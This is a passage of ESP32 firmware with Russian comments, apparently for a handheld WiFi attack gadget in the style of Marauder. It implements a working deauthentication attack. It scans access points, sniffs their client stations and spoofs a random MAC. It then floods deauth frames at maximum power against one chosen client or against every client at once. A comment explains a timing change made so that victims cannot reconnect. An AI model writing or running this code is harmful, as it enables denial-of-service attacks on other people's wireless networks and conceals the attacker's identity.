  esp_wifi_set_mode(WIFI_MODE_AP);
  esp_wifi_set_config(WIFI_IF_AP, &ap_config);
  esp_wifi_start();
  delay(20);

  // Рандомный MAC (как Marauder setMac())
  uint8_t mac[6];
  esp_wifi_get_mac(WIFI_IF_AP, mac);
  mac[0] = (mac[0] & 0xFC) | (esp_random() & 0x03);  // local administered
  mac[1] = esp_random() & 0xFF;
  mac[2] = esp_random() & 0xFF;
  mac[3] = esp_random() & 0xFF;
  mac[4] = esp_random() & 0xFF;
  mac[5] = esp_random() & 0xFF;
  esp_wifi_set_mac(WIFI_IF_AP, mac);

  // Канал цели
  esp_wifi_set_channel(deauthTargetChannel, WIFI_SECOND_CHAN_NONE);
  delay(2);

  // Promiscuous + максимальная мощность
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_max_tx_power(80);  // 20 dBm, как Marauder

  deauthCurrentTarget = stationIdx;
  deauthRunning = true;
  deauthStartTime = millis();
  deauthLastPacket = 0;
  deauthPacketCount = 0;
  deauthLastErr = 0;
  curScreen = SCR_DEAUTH_RUN;

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Deauth Running", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("Target:", 4, 20, 1);
  char macStr[20];
  snprintf(macStr, sizeof macStr, "%02X:%02X:%02X:%02X:%02X:%02X",
           deauthStations[stationIdx].mac[0], deauthStations[stationIdx].mac[1],
           deauthStations[stationIdx].mac[2], deauthStations[stationIdx].mac[3],
           deauthStations[stationIdx].mac[4], deauthStations[stationIdx].mac[5]);
  spr.drawString(macStr, 4, 32, 1);
  spr.setTextColor(TFT_GREEN, TFT_BLACK);
  spr.drawString("Sending deauth...", 4, 48, 1);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("HOLD=stop", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);

}

// Broadcast deauth: атака на ВСЕ станции сразу
void startDeauthBroadcast() {
  if (deauthStationCount == 0) return;

  stopSniffing();
  deauthBroadcastMode = true;

  // Та же инициализация, что и для directed deauth
  esp_wifi_stop();
  delay(50);

  wifi_config_t ap_config = {};
  ap_config.ap.ssid_hidden = 1;
  ap_config.ap.beacon_interval = 10000;
  ap_config.ap.ssid_len = 0;

  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_AP);
  esp_wifi_set_config(WIFI_IF_AP, &ap_config);
  esp_wifi_start();
  delay(50);

  uint8_t mac[6];
  esp_wifi_get_mac(WIFI_IF_AP, mac);
  mac[0] = (mac[0] & 0xFC) | (esp_random() & 0x03);
  mac[1] = esp_random() & 0xFF;
  mac[2] = esp_random() & 0xFF;
  mac[3] = esp_random() & 0xFF;
  mac[4] = esp_random() & 0xFF;
  mac[5] = esp_random() & 0xFF;
  esp_wifi_set_mac(WIFI_IF_AP, mac);

  esp_wifi_set_channel(deauthTargetChannel, WIFI_SECOND_CHAN_NONE);
  delay(5);

  esp_wifi_set_promiscuous(true);
  esp_wifi_set_max_tx_power(82);

  deauthCurrentTarget = -1;  // broadcast mode
  deauthRunning = true;
  deauthStartTime = millis();
  deauthLastPacket = 0;
  deauthPacketCount = 0;
  deauthLastErr = 0;
  curScreen = SCR_DEAUTH_RUN;

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_RED, TFT_BLACK);
  spr.drawString("BROADCAST DEAUTH", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("All stations:", 4, 20, 1);
  char countStr[16];
  snprintf(countStr, sizeof countStr, "%d targets", deauthStationCount);
  spr.drawString(countStr, 4, 32, 1);
  spr.setTextColor(TFT_YELLOW, TFT_BLACK);
  spr.drawString("Flooding deauth...", 4, 48, 1);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("HOLD=stop", 4, 72, 1);
  spr.pushSprite(0, 0);
}

void stopDeauth() {
  if (!deauthRunning) return;
  deauthRunning = false;
  deauthCurrentTarget = -1;

  // Сброс залипшего состояния
  memset(deauthTargetBssid, 0, 6);
  deauthTargetChannel = 0;
  deauthBroadcastMode = false;
  deauthLastErr = 0;
  deauthPacketCount = 0;

  // Возвращаем WiFi в исходное состояние (esp_wifi_stop синхронный — delay не нужен)
  esp_wifi_stop();
  esp_wifi_set_mode(WIFI_MODE_STA);
  esp_wifi_start();
}

// Вызывается из loop() когда curScreen == SCR_DEAUTH_RUN
void tickDeauth() {
  if (!deauthRunning) return;
  // Long press уже обработан в loop() → onBack() → stopDeauth()
  if ((uint32_t)(millis() - deauthLastPacket) < DEAUTH_PERIOD_MS) return;
  deauthLastPacket = millis();

  // Broadcast mode: атакуем ВСЕ станции за один тик
  // (было: 1 станция за тик → каждая получает burst раз в 8×50=400 мс,
  //  клиент успевает переассоциироваться — deauth не работает)
  if (deauthBroadcastMode) {
    for (int i = 0; i < deauthStationCount; i++) {
      if (deauthStations[i].valid) {
        sendDeauthPacket(deauthStations[i].mac, deauthTargetBssid, deauthTargetChannel);
      }
    }
  } else {
    // Directed mode: атакуем одну станцию
    if (deauthCurrentTarget < 0 || deauthCurrentTarget >= deauthStationCount) {
      stopDeauth();
      return;
    }
    sendDeauthPacket(deauthStations[deauthCurrentTarget].mac, deauthTargetBssid, deauthTargetChannel);
  }

  // Обновляем экран раз в 500 мс
  static uint32_t lastDraw = 0;
  if ((uint32_t)(millis() - lastDraw) >= 500) {
    lastDraw = millis();
    char info[32];
    if (deauthLastErr != 0) {
      snprintf(info, sizeof info, "ERR: %d", deauthLastErr);
      spr.setTextColor(TFT_RED, TFT_BLACK);
      spr.drawString(info, 4, 56, 1);
    } else {
      snprintf(info, sizeof info, "Sent: %d", deauthPacketCount);
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
      spr.drawString(info, 4, 56, 1);
    }
    spr.pushSprite(0, 0);
  }
}

// --- Навигация по списку станций ---
// (deauthSelectedStation, deauthStationScroll, deauthTargetNetIdx объявлены в globals)

void handleStationNav() {
  if (encStep != lastStationStep) {
    int delta = encStep - lastStationStep;
    lastStationStep = encStep;
    // +1 для опции "Broadcast All" в конце списка (карусель по count+1)
    deauthSelectedStation = carouselIdx(deauthSelectedStation, deauthStationCount + 1, delta);
    drawStationList();
  }
}

void drawStationList() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  // Заголовок: SSID целевой точки
  char title[33];
  strncpy(title, apSSIDBuf[deauthTargetNetIdx], 32);
  title[32] = 0;
  spr.drawString(title, 2, 2, 1);

  if (deauthStationCount == 0) {
    spr.setTextColor(TFT_YELLOW, TFT_BLACK);
    spr.drawString("No stations yet...", 4, 30, 1);
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    spr.drawString("Sniffing...", 4, 42, 1);
    spr.drawString("OK=nothing BACK", 4, 72, 1);
    spr.pushSprite(0, 0);
    return;
  }

  const int TOP = 14, STEP = 9, VISIBLE = 6;
  // Прокрутка (учитываем +1 для "Broadcast All")
  int totalItems = deauthStationCount + 1;
  if (deauthSelectedStation >= VISIBLE) {
    deauthStationScroll = deauthSelectedStation - VISIBLE + 1;
  } else {
    deauthStationScroll = 0;
  }

  for (int i = 0; i < VISIBLE; i++) {
    int idx = deauthStationScroll + i;
    if (idx >= totalItems) break;
    int y = TOP + i * STEP;

    // Последняя позиция = "Broadcast All"
    if (idx >= deauthStationCount) {
      if (idx == deauthSelectedStation) {
        spr.fillRect(0, y - 1, 160, 9, TFT_RED);
        spr.setTextColor(TFT_WHITE, TFT_RED);
      } else {
        spr.setTextColor(TFT_RED, TFT_BLACK);
      }
      spr.drawString(">> BROADCAST ALL <<", 4, y, 1);
    } else {
      // Обычная станция
      if (idx == deauthSelectedStation) {
        spr.fillRect(0, y - 1, 160, 9, TFT_WHITE);
        spr.setTextColor(TFT_BLACK, TFT_WHITE);
      } else {
        spr.setTextColor(TFT_WHITE, TFT_BLACK);
      }
      char macStr[20];
      snprintf(macStr, sizeof macStr, "%02X:%02X:%02X:%02X:%02X:%02X",
               deauthStations[idx].mac[0], deauthStations[idx].mac[1],
               deauthStations[idx].mac[2], deauthStations[idx].mac[3],
               deauthStations[idx].mac[4], deauthStations[idx].mac[5]);
      spr.drawString(macStr, 4, y, 1);
    }
  }

  if (totalItems > VISIBLE) {
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    char info[12];
    snprintf(info, sizeof info, "%d/%d", deauthSelectedStation + 1, totalItems);
    spr.drawString(info, 128, 2, 1);
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("OK=deauth BACK", 4, 72, 1);
  spr.pushSprite(0, 0);
}

// Открыть список станций для выбранной точки (запускает sniffing)
// forward-decl для lastStationCount (объявлен ниже в tickStationScreen)
static int lastStationCount = -1;
void openStationList(int netIdx) {
  if (netIdx < 0 || netIdx >= apCount) return;
  deauthTargetNetIdx = netIdx;

  // Сохраняем BSSID и канал целевой точки
  uint8_t* bssid = WiFi.BSSID(netIdx);
  if (bssid) memcpy(deauthTargetBssid, bssid, 6);
  deauthTargetChannel = apChannel[netIdx];  // из кэша скана

  // Сбрасываем список станций
  deauthStationCount = 0;
  deauthSelectedStation = 0;
  deauthStationScroll = 0;
  lastStationCount = -1;  // форс-первый рендер
  memset(deauthStations, 0, sizeof(deauthStations));
  deauthStartTime = millis();

  // Включаем sniffing на канале точки
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(50);
  startSniffing(deauthTargetChannel);

  curScreen = SCR_DEAUTH_STATIONS;
  drawStationList();
}

// Запуск deauth-сканирования из главного меню
void startDeauthScan() {
  deauthScanMode = true;
  scanInProgress = true;
  scanStart = millis();
  apCount = 0;
  wifiSelected = 0;
  deauthStationScroll = 0;  // сброс скролла списка станций

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  WiFi.scanNetworks(true, true);

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Deauth: target", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("Scanning...", 20, 35, 2);
  spr.pushSprite(0, 0);

  curScreen = SCR_DEAUTH_SCAN;  // ставим ПОСЛЕ запуска скана
}

// ============================ WIFI SCAN ============================
void startWifiScan() {
  curScreen = SCR_WIFI_SCAN;
  deauthScanMode = false;   // сброс: обычный скан
  scanInProgress = true;
  scanStart = millis();
  apCount = 0;

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  wifiSelected = 0;
  WiFi.scanNetworks(true, true);

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("WiFi Scan", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("Scanning...", 20, 35, 2);
  spr.pushSprite(0, 0);
}

void handleWifiScan() {
  if (!scanInProgress) return;

  int n = WiFi.scanComplete();
  if (n == WIFI_SCAN_RUNNING) {
    if ((uint32_t)(millis() - scanStart) > 15000) {
      WiFi.scanDelete();
      scanInProgress = false;
      showNoNetworks();
    }
    return;
  }
  if (n == WIFI_SCAN_FAILED) {
    scanInProgress = false;
    showScanFailed();
    return;
  }

  apCount = min(n, AP_CAP);  // clamp to buffer size (OOB fix)
  for (int i = 0; i < apCount; i++) {
    String s = WiFi.SSID(i);
    s.toCharArray(apSSIDBuf[i], 33);
    apRSSI[i] = WiFi.RSSI(i);
    apChannel[i] = WiFi.channel(i);
  }
  WiFi.scanDelete();
  scanInProgress = false;
  drawWifiResults();
}

void drawWifiResults() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(deauthScanMode ? "Deauth: target" : "WiFi Networks", 2, 2, 1);

  if (apCount == 0) { showNoNetworks(); return; }

  int scroll = calcScroll(wifiSelected, apCount, LIST_VISIBLE);

  for (int i = 0; i < LIST_VISIBLE; i++) {
    int idx = scroll + i;
    if (idx >= apCount) break;
    int y = LIST_TOP + i * LIST_STEP;

    if (idx == wifiSelected) {
      spr.fillRect(0, y - 1, 158, LIST_STEP, TFT_WHITE);
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
    }

    char ssid[16];
    strncpy(ssid, apSSIDBuf[idx], 15);
    ssid[15] = 0;
    spr.drawString(ssid, 4, y, 1);

    char rssiStr[8];
    snprintf(rssiStr, sizeof rssiStr, "%d", apRSSI[idx]);
    if (idx == wifiSelected) {
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_YELLOW, TFT_BLACK);
    }
    spr.drawString(rssiStr, 156 - spr.textWidth(rssiStr, 1), y, 1);
  }

  if (apCount > LIST_VISIBLE) {
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    char info[12];
    snprintf(info, sizeof info, "%d/%d", wifiSelected + 1, apCount);
    spr.drawString(info, 128, 2, 1);
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("ENC=scroll BACK", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);
}

void handleWifiNav() {
  if (apCount <= 0) return;  // guard: no networks
  if (encStep != lastWifiStep) {
    int delta = encStep - lastWifiStep;
    lastWifiStep = encStep;
    wifiSelected = carouselIdx(wifiSelected, apCount, delta);
    drawWifiResults();
  }
}

// Обновление списка станций: перерисовка при появлении новых (sniffer CB
// заполняет массив асинхронно, из loop() рисуем по флагу)
static uint32_t lastStationDraw = 0;
// lastStationCount объявлен выше (forward-decl) — здесь используем без redefine
void tickStationScreen() {
  if (deauthStationCount != lastStationCount) {
    lastStationCount = deauthStationCount;
    deauthSelectedStation = constrain(deauthSelectedStation, 0, deauthStationCount - 1);
    drawStationList();
  }
  // Периодическая перерисовка (индикатор "sniffing", время)
  if (millis() - lastStationDraw > 1000) {
    lastStationDraw = millis();
    if (deauthStationCount == 0) drawStationList();
  }
}

void showNoNetworks() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("WiFi Scan", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("No networks", 30, 35, 2);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK", 60, 60, 1);
  spr.pushSprite(0, 0);
}

void showScanFailed() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_RED, TFT_BLACK);
  spr.drawString("Scan FAILED", 20, 35, 2);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK", 60, 60, 1);
  spr.pushSprite(0, 0);
}
